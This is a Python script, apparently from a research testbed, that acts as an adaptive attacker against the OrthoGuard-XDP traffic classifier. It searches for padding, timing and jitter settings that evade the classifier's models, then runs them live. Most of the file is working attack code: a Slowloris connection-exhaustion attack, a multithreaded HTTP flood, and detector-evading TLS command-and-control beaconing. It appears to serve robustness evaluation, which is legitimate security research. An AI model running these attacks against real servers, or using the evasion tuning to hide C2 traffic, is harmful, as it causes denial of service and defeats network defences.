#!/usr/bin/env python3
"""White-box EoT adaptive attacker for OrthoGuard-XDP (Phase 4B).

Attacker knows the exported OrthoGuard-Bidir Tier-1/Tier-2 models and
calibration (thresholds, experts, features) but NOT the per-flow
epoch_salt / sticky expert assignment (uniform over {0,1,2} at flow
creation). For each manipulation budget tier B0..B4 it searches socket
parameterizations minimizing the EoT objective

    J(theta) = mean_k Tier2WeightedScore_k(x(theta))
               + gamma * I[Tier1FastDrop(x(theta))]

where k ranges over the unknown sticky-expert assignment and x(theta)
is the documented analytic 18-feature simulator at the pkt_count=6
snapshot. The winning theta*_m is then executed LIVE over real
TCP/TLS sockets; live ASR and victim impact are measured objectively
(TLS: server-acknowledged beacons; Slowloris: victim probe via the
orchestrator's concurrent probe agent; Flood: completed responses).

Dummy-heartbeat ratio (tls only) adds separate dummy TLS connections;
it does not alter the beacon flow's own feature vector (documented
limitation: per-flow dilution via in-connection dummy appdata would
break the one-line beacon protocol of the victim C2 server).

Exactly one JSON object is printed to stdout.
"""

import argparse
import errno
import json
import math
import random
import selectors
import socket
import ssl
import sys
import threading
import time
from pathlib import Path

import numpy as np

REPO = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO / "control_plane"))
import ortho_trainer as ot  # noqa: E402

STOP = threading.Event()


def _signal_handler(signum, frame):
    STOP.set()


BUDGETS = ("B0", "B1", "B2", "B3", "B4")

# theta keys per family with per-budget ranges (lo, hi, int?)
TLS_RANGES = {
    "B0": {"pad_bytes": (0, 0), "interval_ms": (250, 250),
           "jitter_frac": (0.0, 0.0), "burst_beacons": (1, 1),
           "dummy_heartbeat_ratio": (0.0, 0.0)},
    "B1": {"pad_bytes": (64, 256), "interval_ms": (200, 400),
           "jitter_frac": (0.0, 0.3), "burst_beacons": (1, 1),
           "dummy_heartbeat_ratio": (0.0, 0.0)},
    "B2": {"pad_bytes": (256, 1024), "interval_ms": (150, 600),
           "jitter_frac": (0.0, 0.6), "burst_beacons": (1, 2),
           "dummy_heartbeat_ratio": (0.0, 0.3)},
    "B3": {"pad_bytes": (512, 2048), "interval_ms": (100, 900),
           "jitter_frac": (0.0, 1.0), "burst_beacons": (1, 3),
           "dummy_heartbeat_ratio": (0.0, 0.6)},
    "B4": {"pad_bytes": (1024, 4096), "interval_ms": (50, 1500),
           "jitter_frac": (0.0, 1.0), "burst_beacons": (2, 6),
           "dummy_heartbeat_ratio": (0.0, 1.0)},
}
SLOW_RANGES = {
    "B0": {"header_pad_bytes": (0, 0), "send_interval_ms": (2000, 2000),
           "jitter_frac": (0.0, 0.0), "conns": (160, 160),
           "init_burst_headers": (1, 1)},
    "B1": {"header_pad_bytes": (64, 256), "send_interval_ms": (1500, 2000),
           "jitter_frac": (0.0, 0.3), "conns": (160, 160),
           "init_burst_headers": (1, 1)},
    "B2": {"header_pad_bytes": (256, 600), "send_interval_ms": (1000, 1800),
           "jitter_frac": (0.0, 0.6), "conns": (160, 180),
           "init_burst_headers": (1, 2)},
    "B3": {"header_pad_bytes": (400, 850), "send_interval_ms": (800, 1500),
           "jitter_frac": (0.0, 1.0), "conns": (180, 220),
           "init_burst_headers": (2, 3)},
    "B4": {"header_pad_bytes": (600, 850), "send_interval_ms": (800, 2500),
           "jitter_frac": (0.0, 1.0), "conns": (200, 260),
           "init_burst_headers": (2, 4)},
}
FLOOD_RANGES = {
    "B0": {"query_pad_bytes": (0, 0), "inter_req_delay_ms": (0, 0),
           "jitter_frac": (0.0, 0.0), "reqs_per_conn": (1000000, 1000000)},
    "B1": {"query_pad_bytes": (0, 300), "inter_req_delay_ms": (0, 2),
           "jitter_frac": (0.0, 0.3), "reqs_per_conn": (50, 200)},
    "B2": {"query_pad_bytes": (200, 800), "inter_req_delay_ms": (0, 5),
           "jitter_frac": (0.0, 0.6), "reqs_per_conn": (20, 100)},
    "B3": {"query_pad_bytes": (400, 1500), "inter_req_delay_ms": (0, 10),
           "jitter_frac": (0.0, 1.0), "reqs_per_conn": (10, 50)},
    "B4": {"query_pad_bytes": (800, 3000), "inter_req_delay_ms": (0, 25),
           "jitter_frac": (0.0, 1.0), "reqs_per_conn": (5, 25)},
}
RANGES = {"tls_c2": TLS_RANGES, "slowloris": SLOW_RANGES,
          "http_flood": FLOOD_RANGES}
INT_KEYS = {"pad_bytes", "burst_beacons", "conns", "init_burst_headers",
            "query_pad_bytes", "reqs_per_conn", "header_pad_bytes"}


def _features_from_packets(packets, iats_us, srv_pkts, srv_bytes):
    """packets: list of (frame_len, syn, ack, psh). iats_us: inter-packet
    gaps (len == len(packets)-1). Returns int64[18]."""
    lens = [int(p[0]) for p in packets]
    pkt = len(lens)
    byte_count = int(sum(lens))
    mn = min(lens) if lens else 0
    mx = max(lens) if lens else 0
    duration = int(sum(iats_us)) if iats_us else 0
    if iats_us:
        mean_iat = int(sum(iats_us) // len(iats_us))
        min_iat = int(min(iats_us))
        max_iat = int(max(iats_us))
    else:
        mean_iat = min_iat = max_iat = 0
    feat = np.zeros(18, dtype=np.int64)
    feat[0] = pkt
    feat[1] = byte_count
    feat[2] = byte_count // pkt if pkt else 0
    feat[3] = mn
    feat[4] = mx
    feat[5] = duration
    feat[6] = mean_iat
    feat[7] = min_iat
    feat[8] = max_iat
    feat[9] = sum(1 for p in packets if p[1])
    feat[10] = sum(1 for p in packets if p[3])
    feat[11] = sum(1 for p in packets if p[2])
    feat[12] = mx - mn
    feat[13] = (max_iat - min_iat) if pkt > 1 else 0
    feat[14] = sum(1 for x in lens if x <= 100)
    feat[15] = int(srv_pkts)
    feat[16] = int(srv_bytes)
    feat[17] = (pkt * 100) // (int(srv_pkts) + 1)
    return feat


def simulate(family, theta):
    """Analytic 18-feature vector at the pkt_count=6 snapshot."""
    if family == "tls_c2":
        pad = int(theta["pad_bytes"])
        appdata = 54 + 60 + pad
        burst = max(1, int(theta["burst_beacons"]))
        packets = [(54, 1, 0, 0), (54, 0, 1, 0), (1254, 0, 1, 0),
                   (54, 0, 1, 0), (454, 0, 1, 0)]
        interval_us = int(theta["interval_ms"]) * 1000
        jit = float(theta["jitter_frac"])
        last_iat = max(1000, int(interval_us * 0.1))
        iats = [8000, 2000, 8000, 2000, last_iat]
        # Pipelined burst beacons on the same connection: snapshot is
        # taken at the final burst packet so pad/interval/jitter/burst
        # all move the feature vector.
        for b in range(burst):
            packets.append((appdata, 0, 1, 1))
            if b > 0:
                if b % 2 == 1:
                    iats.append(int(interval_us * (1.0 - jit)))
                else:
                    iats.append(int(interval_us * (1.0 + jit)))
        return _features_from_packets(packets, iats, 3, 3600)
    if family == "slowloris":
        pad = int(theta["header_pad_bytes"])
        interval_us = int(theta["send_interval_ms"]) * 1000
        jit = float(theta["jitter_frac"])
        k_iat_mean = interval_us
        k_iat_min = int(interval_us * (1.0 - jit))
        k_iat_max = int(interval_us * (1.0 + jit))
        packets = [(54, 1, 0, 0), (54, 0, 1, 0)]
        iats = [8000, 2000]
        burst = max(1, int(theta["init_burst_headers"]))
        for b in range(burst):
            if len(packets) >= 6:
                break
            seg = (pad + 120) if b == 0 else (pad + 20)
            packets.append((54 + seg, 0, 1, 1))
            iats.append(2000)
        while len(packets) < 6:
            packets.append((54 + pad + 40, 0, 1, 1))
            iats.append(k_iat_mean)
        # Realize iat spread from jitter on the keepalive gaps.
        if jit > 0 and len(iats) > 3:
            iats[3] = k_iat_min
            iats[-1] = k_iat_max
        return _features_from_packets(packets, iats, 0, 0)
    # http_flood
    pad = int(theta["query_pad_bytes"])
    req_len = 54 + 120 + pad
    packets = [(54, 1, 0, 0), (54, 0, 1, 0), (req_len, 0, 1, 1),
               (54, 0, 1, 0), (req_len, 0, 1, 1), (54, 0, 1, 0)]
    delay_us = int(theta["inter_req_delay_ms"]) * 1000
    jit = float(theta["jitter_frac"])
    iat_r = max(1000, delay_us + 2000)
    iats = [8000, 2000, iat_r, int(iat_r * (1.0 - jit)) if jit else iat_r,
            int(iat_r * (1.0 + jit)) if jit else iat_r]
    return _features_from_packets(packets, iats, 3, 660)


def _sample_theta(rng, ranges):
    th = {}
    for k, (lo, hi) in ranges.items():
        if k in INT_KEYS:
            th[k] = int(rng.randint(int(lo), int(hi)))
        else:
            th[k] = float(rng.uniform(float(lo), float(hi)))
    return th


def _clamp_theta(theta, ranges):
    out = {}
    for k, (lo, hi) in ranges.items():
        v = theta[k]
        v = max(float(lo), min(float(hi), float(v)))
        out[k] = int(round(v)) if k in INT_KEYS else float(v)
    return out


def optimize(family, budget, tier1_nodes, tier2_by_expert, sticky,
             threshold, gamma, seed, candidates):
    ranges = RANGES[family][budget]

    def objective(theta):
        fastdrop = 0
        total = 0.0
        weighted = []
        for k in range(3):
            feat = simulate(family, theta)
            if k == 0:
                t1 = ot.eval_tier1_nodes(tier1_nodes, feat)
                fastdrop = 1 if t1 == 1 else 0
            soft = ot.eval_tier2_all(tier2_by_expert, feat, k, sticky, threshold)
            weighted.append(int(soft["weighted_score"]))
            total += float(soft["weighted_score"])
        return total / 3.0 + float(gamma) * fastdrop, weighted, fastdrop

    if budget == "B0":
        theta0 = {k: (lo if k in INT_KEYS else float(lo))
                  for k, (lo, hi) in ranges.items()}
        # B0 ranges are points; jitter 0.0 etc. already lo==hi.
        j, w, fd = objective(theta0)
        return theta0, {"mean_weighted": j - float(gamma) * fd,
                        "per_expert_weighted": w, "tier1_fastdrop": bool(fd),
                        "gamma": float(gamma), "J": float(j)}
    family_offset = {"tls_c2": 101, "slowloris": 202, "http_flood": 303}[family]
    rng = random.Random(int(seed) * 1009 + BUDGETS.index(budget) * 7919
                        + family_offset)
    best_theta, best_j, best_w, best_fd = None, None, None, 0
    n_rand = max(1, int(candidates) - 40)
    pool = [_sample_theta(rng, ranges) for _ in range(n_rand)]
    for theta in pool:
        j, w, fd = objective(theta)
        if best_j is None or j < best_j:
            best_theta, best_j, best_w, best_fd = dict(theta), j, w, fd
    for _ in range(40):
        pert = {}
        for k, v in best_theta.items():
            if k in INT_KEYS:
                base = max(1.0, float(v))
                pert[k] = int(round(base * math.exp(rng.uniform(-0.3, 0.3))))
            else:
                pert[k] = float(v) * math.exp(rng.uniform(-0.3, 0.3))
        pert = _clamp_theta(pert, ranges)
        j, w, fd = objective(pert)
        if j < best_j:
            best_theta, best_j, best_w, best_fd = dict(pert), j, w, fd
    return best_theta, {"mean_weighted": float(
        sum(best_w) / 3.0), "per_expert_weighted": [int(x) for x in best_w],
        "tier1_fastdrop": bool(best_fd), "gamma": float(gamma),
        "J": float(best_j)}


def _tls_context():
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.minimum_version = ssl.TLSVersion.TLSv1_3
    ctx.maximum_version = ssl.TLSVersion.TLSv1_3
    return ctx


def _c2_port(args):
    return int(getattr(args, 'c2_port', 9443) or 9443)


def _c2_sni(args):
    return getattr(args, 'sni', None) or getattr(args, 'target', 'c2.victim.local')


def _https_beacon_frame(body, sni):
    return (b'POST /v1/beacon HTTP/1.1\r\nHost: ' + sni.encode()
            + b'\r\nContent-Type: application/json\r\nContent-Length: '
            + str(len(body)).encode() + b'\r\nConnection: keep-alive\r\n\r\n' + body)


def run_tls(theta, args, deadline):
    ctx = _tls_context()
    rng = random.Random(int(args.seed) + 777)
    lock = threading.Lock()
    counters = {"attempted": 0, "delivered": 0, "errors": 0,
                "bytes_sent": 0, "dummy_sent": 0}
    pad = int(theta["pad_bytes"])
    interval_s = float(theta["interval_ms"]) / 1000.0
    jit = float(theta["jitter_frac"])
    burst = max(1, int(theta["burst_beacons"]))
    dummy_ratio = float(theta["dummy_heartbeat_ratio"])

    def beacon():
        # One TLS connection with burst_beacons pipelined appdata
        # payloads (matching the simulator packet list). The victim
        # server answers the first line then closes, so delivered
        # counts ok responses actually received.
        raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        raw.settimeout(2.0)
        raw.bind((args.source_ip, 0))
        raw.connect((args.target, _c2_port(args)))
        ssock = ctx.wrap_socket(raw, server_hostname=_c2_sni(args))
        try:
            if getattr(args, 'transport', 'raw-tls') == 'https-c2':
                ok_count = 0
                ssock.settimeout(2.0)
                for _ in range(max(1, burst)):
                    with lock:
                        counters["attempted"] += 1
                        seq = counters["attempted"]
                    payload = {"cmd": "beacon", "seq": seq}
                    if pad > 0:
                        payload["pad"] = "x" * pad
                    frame = _https_beacon_frame((json.dumps(payload) + "\n").encode(), _c2_sni(args))
                    with lock:
                        counters["bytes_sent"] += len(frame)
                    ssock.sendall(frame)
                    received = b""
                    try:
                        while b"\r\n\r\n" not in received and len(received) < 65536:
                            chunk = ssock.recv(4096)
                            if not chunk:
                                break
                            received += chunk
                    except (socket.timeout, ssl.SSLError, OSError):
                        break
                    if b" 200 " in received.split(b"\r\n", 1)[0]:
                        ok_count += 1
                    else:
                        break
                with lock:
                    counters["delivered"] += int(ok_count)
                return ok_count > 0
            for _ in range(max(1, burst)):
                with lock:
                    counters["attempted"] += 1
                    seq = counters["attempted"]
                payload = {"cmd": "beacon", "seq": seq}
                if pad > 0:
                    payload["pad"] = "x" * pad
                data = (json.dumps(payload) + "\n").encode()
                with lock:
                    counters["bytes_sent"] += len(data)
                ssock.sendall(data)
            received = b""
            ssock.settimeout(1.0)
            while True:
                try:
                    chunk = ssock.recv(4096)
                except (socket.timeout, ssl.SSLError, OSError):
                    break
                if not chunk:
                    break
                received += chunk
            ok_count = sum(1 for tok in received.replace(b'"ok"', b'ok').split() if tok == b'ok')
            with lock:
                counters["delivered"] += int(ok_count)
            return ok_count > 0
        finally:
            try:
                ssock.close()
            except OSError:
                pass

    def dummy():
        raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        raw.settimeout(2.0)
        raw.bind((args.source_ip, 0))
        raw.connect((args.target, _c2_port(args)))
        with lock:
            counters["dummy_sent"] += 1
        ssock = ctx.wrap_socket(raw, server_hostname=_c2_sni(args))
        try:
            if getattr(args, 'transport', 'raw-tls') == 'https-c2':
                ssock.sendall(_https_beacon_frame(b'{"cmd":"ping"}\n', _c2_sni(args)))
            else:
                ssock.sendall(b'{"cmd":"ping"}\n')
            ssock.recv(4096)
        except Exception:
            pass
        finally:
            try:
                ssock.close()
            except OSError:
                pass

    def worker():
        while not STOP.is_set() and time.monotonic() < deadline:
            try:
                if dummy_ratio > 0 and rng.random() < dummy_ratio:
                    dummy()
                beacon()
            except Exception:
                with lock:
                    counters["errors"] += 1
            if STOP.is_set():
                break
            wait_s = interval_s * (1.0 + rng.uniform(-jit, jit)) if jit else interval_s
            STOP.wait(max(0.01, wait_s))

    threads = [threading.Thread(target=worker, daemon=True)
               for _ in range(int(args.count))]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=max(0.0, deadline - time.monotonic()) + 10)
    dur = max(0.001, time.monotonic() - (deadline - float(args.duration)))
    att = counters["attempted"]
    avg_app = (counters["bytes_sent"] / float(att)) if att else 0.0
    baseline_app = 60.0
    return {"beacons_attempted": int(att),
            "beacons_delivered": int(counters["delivered"]),
            "valid_per_sec": counters["delivered"] / dur,
            "bytes_sent": int(counters["bytes_sent"]),
            "overhead_pct": ((avg_app - baseline_app) / baseline_app * 100.0) if att else 0.0,
            "dummy_sent": int(counters["dummy_sent"]),
            "errors": int(counters["errors"]),
            "delivered_ratio": (counters["delivered"] / float(att)) if att else 0.0}


def run_slowloris(theta, args, deadline):
    rng = random.Random(int(args.seed) + 555)
    sel = selectors.DefaultSelector()
    conns = {}
    target_n = int(theta["conns"])
    counters = {"opened": 0, "failed": 0, "failed_attempts": 0,
                "replacements": 0, "bytes_sent": 0, "keepalives": 0,
                "send_errors": 0}
    reached_full = [False]
    next_attempt_ts = [0.0]  # reconnect pacing vs saturated server (see attack_slowloris)

    class C:
        __slots__ = ("sock", "state", "out", "next_send", "tick", "opened")

        def __init__(self, s):
            self.sock = s
            self.state = "connecting"
            self.out = b""
            self.next_send = 0.0
            self.tick = 0
            self.opened = False

    def new_attempt():
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            s.setblocking(False)
            s.bind((args.source_ip, 0))
            rc = s.connect_ex((args.target, args.port))
        except OSError:
            counters["failed_attempts"] += 1
            s.close()
            return None
        if rc not in (0, errno.EINPROGRESS, errno.EAGAIN, errno.EWOULDBLOCK):
            counters["failed_attempts"] += 1
            s.close()
            return None
        c = C(s)
        conns[s.fileno()] = c
        sel.register(s, selectors.EVENT_WRITE, c)
        return c

    def update_events(c):
        events = selectors.EVENT_WRITE if c.state == 'connecting' else selectors.EVENT_READ
        if c.state != 'connecting' and c.out:
            events |= selectors.EVENT_WRITE
        try:
            sel.modify(c.sock, events, c)
        except Exception:
            pass

    def drop(c, was_opened):
        fd = c.sock.fileno()
        try:
            sel.unregister(c.sock)
        except Exception:
            pass
        try:
            c.sock.close()
        except OSError:
            pass
        conns.pop(fd, None)
        if was_opened:
            counters["failed"] += 1

    def initial_block():
        pad = int(theta["header_pad_bytes"])
        lines = ["GET / HTTP/1.1", "Host: %s:%d" % (args.target, args.port),
                 "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)"]
        if pad > 0:
            lines.append("X-Pad-0: " + "x" * pad)
        return ("\r\n".join(lines) + "\r\n").encode()

    def keepalive():
        pad = int(theta["header_pad_bytes"])
        if pad > 0:
            return ("X-Pad-k: " + "x" * pad + "\r\n").encode()
        return b"X-a: b\r\n"

    def interval():
        base = float(theta["send_interval_ms"]) / 1000.0
        jit = float(theta["jitter_frac"])
        return max(0.1, base * (1.0 + rng.uniform(-jit, jit)) if jit else base)

    while len(conns) < target_n and not STOP.is_set() \
            and time.monotonic() < deadline:
        if new_attempt() is None:
            time.sleep(0.01)
    while not STOP.is_set() and time.monotonic() < deadline:
        while len(conns) < target_n and not STOP.is_set() \
                and time.monotonic() < deadline and time.monotonic() >= next_attempt_ts[0]:
            if new_attempt() is None:
                break
            next_attempt_ts[0] = time.monotonic() + 0.025
        opened = [c for c in conns.values() if c.opened]
        timeout = 0.05
        wake_ts = next_attempt_ts[0] if len(conns) < target_n else None
        if opened:
            nxt = min(c.next_send for c in opened)
            wake_ts = nxt if wake_ts is None else min(wake_ts, nxt)
        if wake_ts is not None:
            timeout = max(0.01, wake_ts - time.monotonic())
        events = sel.select(timeout)
        now = time.monotonic()
        for key, mask in events:
            c = key.data
            if key.fd not in conns:
                continue
            if c.state == "connecting":
                if mask & selectors.EVENT_WRITE:
                    err = c.sock.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR)
                    if err != 0:
                        drop(c, False)
                        counters["failed_attempts"] += 1
                        continue
                    c.state = "open"
                    c.opened = True
                    counters["opened"] += 1
                    if reached_full[0]:
                        counters["replacements"] += 1
                    elif sum(1 for x in conns.values() if x.opened) >= target_n:
                        reached_full[0] = True
                    burst_n = max(1, int(theta["init_burst_headers"]))
                    block = initial_block()
                    step = max(1, len(block) // burst_n)
                    for bi in range(burst_n):
                        chunk = block[bi * step:(bi + 1) * step] if bi < burst_n - 1 else block[bi * step:]
                        c.out += chunk
                        counters["bytes_sent"] += len(chunk)
                    c.next_send = now + interval()
                    update_events(c)
                continue
            if mask & selectors.EVENT_READ:
                try:
                    peek = c.sock.recv(4096, socket.MSG_PEEK)
                except (ConnectionResetError, BrokenPipeError):
                    peek = b""
                except BlockingIOError:
                    peek = None
                except OSError:
                    peek = b""
                if peek == b"":
                    drop(c, True)
                    continue
                if peek:
                    try:
                        c.sock.recv(4096)
                    except OSError:
                        drop(c, True)
                        continue
            if mask & selectors.EVENT_WRITE and c.out:
                try:
                    sent = c.sock.send(c.out)
                    c.out = c.out[sent:]
                except (BrokenPipeError, ConnectionResetError, OSError):
                    counters["send_errors"] += 1
                    drop(c, True)
                    continue
                except BlockingIOError:
                    pass
                update_events(c)
        now = time.monotonic()
        for c in list(conns.values()):
            if c.state != "open":
                continue
            if now >= c.next_send:
                payload = keepalive()
                c.out += payload
                counters["bytes_sent"] += len(payload)
                counters["keepalives"] += 1
                c.tick += 1
                c.next_send = now + interval()
            if c.out:
                try:
                    sent = c.sock.send(c.out)
                    c.out = c.out[sent:]
                except (BrokenPipeError, ConnectionResetError, OSError):
                    counters["send_errors"] += 1
                    drop(c, True)
                except BlockingIOError:
                    pass
                else:
                    update_events(c)
    active = sum(1 for c in conns.values() if c.opened)
    for c in list(conns.values()):
        try:
            sel.unregister(c.sock)
        except Exception:
            pass
        c.sock.close()
    sel.close()
    return {"conns_opened": counters["opened"],
            "conns_failed": counters["failed"],
            "active_at_end": int(active),
            "keepalives_sent": counters["keepalives"],
            "bytes_sent": counters["bytes_sent"],
            "send_errors": counters["send_errors"],
            "replacements": counters["replacements"],
            "failed_attempts": counters["failed_attempts"]}


def run_flood(theta, args, deadline):
    import http.client
    rng = random.Random(int(args.seed) + 999)
    lock = threading.Lock()
    counters = {"sent": 0, "completed": 0, "errors": 0, "reconnects": 0,
                "bytes_sent": 0}
    pad = int(theta["query_pad_bytes"])
    delay_s = float(theta["inter_req_delay_ms"]) / 1000.0
    jit = float(theta["jitter_frac"])
    per_conn = int(theta["reqs_per_conn"])

    def worker():
        conn = None
        done_on_conn = 0
        while not STOP.is_set() and time.monotonic() < deadline:
            if conn is None:
                try:
                    conn = http.client.HTTPConnection(
                        args.target, args.port, timeout=0.5,
                        source_address=(args.source_ip, 0))
                except Exception:
                    with lock:
                        counters["errors"] += 1
                    STOP.wait(0.05)
                    continue
            path = "/?q=%08x&pad=%s" % (rng.getrandbits(32), "x" * pad)
            headers = {"Host": "%s:%d" % (args.target, args.port),
                       "Cookie": "sid=%08x; pad=%s" % (rng.getrandbits(32), "y" * (pad // 2))}
            req_bytes = len(path) + sum(len(k) + len(v) for k, v in headers.items()) + 30
            try:
                conn.request("GET", path, headers=headers)
                with lock:
                    counters["sent"] += 1
                    counters["bytes_sent"] += req_bytes
                resp = conn.getresponse()
                resp.read()
                with lock:
                    counters["completed"] += 1
                done_on_conn += 1
            except Exception:
                with lock:
                    counters["errors"] += 1
                    counters["reconnects"] += 1
                try:
                    conn.close()
                except Exception:
                    pass
                conn = None
                done_on_conn = 0
                STOP.wait(0.02)
                continue
            if done_on_conn >= per_conn:
                try:
                    conn.close()
                except Exception:
                    pass
                conn = None
                done_on_conn = 0
                with lock:
                    counters["reconnects"] += 1
            if STOP.is_set():
                break
            wait_s = delay_s * (1.0 + rng.uniform(-jit, jit)) if jit else delay_s
            if wait_s > 0:
                STOP.wait(wait_s)
        if conn is not None:
            try:
                conn.close()
            except Exception:
                pass

    threads = [threading.Thread(target=worker, daemon=True)
               for _ in range(int(args.count))]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=max(0.0, deadline - time.monotonic()) + 10)
    dur_used = float(args.duration)
    return {"requests_sent": counters["sent"],
            "responses_completed": counters["completed"],
            "errors": counters["errors"],
            "reconnects": counters["reconnects"],
            "bytes_sent": counters["bytes_sent"],
            "completed_per_sec": counters["completed"] / dur_used if dur_used else 0.0}


def build_parser():
    p = argparse.ArgumentParser(description="EoT adaptive attacker (live sockets)")
    p.add_argument("--family", choices=["tls_c2", "slowloris", "http_flood"],
                   required=True)
    p.add_argument("--budget", choices=list(BUDGETS), required=True)
    p.add_argument("--duration", type=float, default=15.0)
    p.add_argument("--model-dir", default=str(REPO / "models" / "phase4b"))
    p.add_argument("--calibration", default=None)
    p.add_argument("--target", default="10.10.2.2")
    p.add_argument("--port", type=int, default=8080)
    p.add_argument("--c2-port", type=int, default=9443)
    p.add_argument("--transport", choices=["raw-tls", "https-c2"], default="raw-tls")
    p.add_argument("--sni", default="c2.victim.local")
    p.add_argument("--source-ip", default="10.10.1.2")
    p.add_argument("--seed", type=int, default=42)
    p.add_argument("--count", type=int, default=4,
                   help="tls clients / flood workers (slowloris uses theta conns)")
    p.add_argument("--gamma", type=float, default=100.0)
    p.add_argument("--candidates", type=int, default=200)
    p.add_argument("--output", default=None)
    return p


def main(argv=None):
    import signal as _signal
    _signal.signal(_signal.SIGTERM, _signal_handler)
    _signal.signal(_signal.SIGINT, _signal_handler)
    args = build_parser().parse_args(argv)
    model_dir = Path(args.model_dir)
    t1_nodes = ot.load_tier1_nodes(str(model_dir / "ortho_bidir_tier1.csv"))
    t2_nodes = ot.load_tier2_nodes(str(model_dir / "ortho_bidir_tier2.csv"))
    cal_path = Path(args.calibration) if args.calibration else (model_dir / "calibration.json")
    sticky, threshold = 20, 0
    if cal_path.exists():
        cal = json.loads(cal_path.read_text(encoding="utf-8"))
        bidir_cfg = cal.get("bidir", {}) if isinstance(cal, dict) else {}
        sticky = int(bidir_cfg.get("sticky_weight_x10", 20))
        threshold = int(bidir_cfg.get("tier2_vote_threshold", 0))
    theta, objective = optimize(args.family, args.budget, t1_nodes, t2_nodes,
                                sticky, threshold, float(args.gamma),
                                int(args.seed), int(args.candidates))
    feat_by_k = {}
    sim = {}
    for k in range(3):
        feat = simulate(args.family, theta)
        feat_by_k[k] = feat
    feat0 = feat_by_k[0]
    t1 = ot.eval_tier1_nodes(t1_nodes, feat0)
    per_k = []
    for k in range(3):
        soft = ot.eval_tier2_all(t2_nodes, feat_by_k[k], k, sticky, threshold)
        per_k.append(soft)
    simulated = {"tier1_class": int(t1),
                 "per_expert_scores": [int(s["weighted_score"]) for s in per_k],
                 "per_expert_classes": [int(s["is_attack"]) for s in per_k],
                 "features": [int(x) for x in feat0]}
    start = time.monotonic()
    deadline = start + float(args.duration)
    if args.family == "tls_c2":
        live = run_tls(theta, args, deadline)
    elif args.family == "slowloris":
        live = run_slowloris(theta, args, deadline)
    else:
        live = run_flood(theta, args, deadline)
    result = {"family": args.family, "budget": args.budget,
              "theta": theta, "objective": objective,
              "simulated": simulated, "live": live,
              "duration_s": time.monotonic() - start, "seed": int(args.seed)}
    if args.output:
        try:
            with open(args.output, "w", encoding="utf-8") as fh:
                fh.write(json.dumps(result, sort_keys=True) + "\n")
        except OSError as exc:
            print("eot_adaptive_attacker: cannot write --output: %s" % exc,
                  file=sys.stderr)
    print(json.dumps(result, sort_keys=True), flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
